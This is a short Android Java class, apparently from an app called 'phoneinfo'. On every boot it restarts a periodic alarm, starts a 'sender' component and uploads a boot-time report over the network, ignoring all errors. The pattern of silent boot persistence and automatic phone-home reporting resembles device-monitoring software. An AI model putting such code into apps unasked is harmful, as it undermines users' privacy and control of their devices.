package com.example.phoneinfo;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

public class BootReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context ctx, Intent intent) {
        try {
            ScheduleHelper.startPeriodicAlarm(ctx);
            ScheduleHelper.tryStartSender(ctx);
            new Thread(() -> Net.postFile("boot", "boot.txt",
                    "Device booted at " + Net.now())).start();
        } catch (Exception ignored) {}
    }
}
